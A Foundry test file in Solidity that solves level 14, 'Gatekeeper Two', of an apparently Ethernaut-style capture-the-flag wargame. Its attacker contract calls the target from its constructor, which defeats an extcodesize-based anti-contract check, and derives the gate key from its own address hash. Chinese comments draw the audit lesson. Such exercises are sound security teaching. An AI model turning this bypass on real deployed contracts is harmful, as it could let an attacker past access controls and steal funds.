// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {GatekeeperTwoFactory} from "../src/levels/GatekeeperTwoFactory.sol";
import {GatekeeperTwo} from "../src/levels/GatekeeperTwo.sol";

// 全部攻击在构造函数里完成：
//   - 构造函数运行中 extcodesize(自己) == 0 → 过门 2
//   - msg.sender(自己) != tx.origin → 过门 1
//   - key = NOT(keccak256(自己) 高 8 字节) → 过门 3
contract GatekeeperTwoAttacker {
    constructor(address target) {
        uint64 k = uint64(bytes8(keccak256(abi.encodePacked(address(this))))) ^ type(uint64).max;
        GatekeeperTwo(target).enter(bytes8(k));
    }
}

// Level 14: Gatekeeper Two
// extcodesize == 0 挡不住合约：构造函数窗口期代码大小为零
// 审计教训：extcodesize 反合约检查形同虚设
contract Level14_GatekeeperTwo_Test is Test {
    address public player = makeAddr("player");
    GatekeeperTwoFactory public factory;
    GatekeeperTwo public instance;

    function setUp() public {
        factory = new GatekeeperTwoFactory();
        instance = GatekeeperTwo(factory.createInstance(player));
    }

    function test_Solve() public {
        // 双参数 prank：构造函数的 tx.origin = player → entrant = player
        vm.prank(player, player);
        new GatekeeperTwoAttacker(address(instance));

        assertEq(instance.entrant(), player, "entrant not set");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 14 not cleared"
        );
    }
}
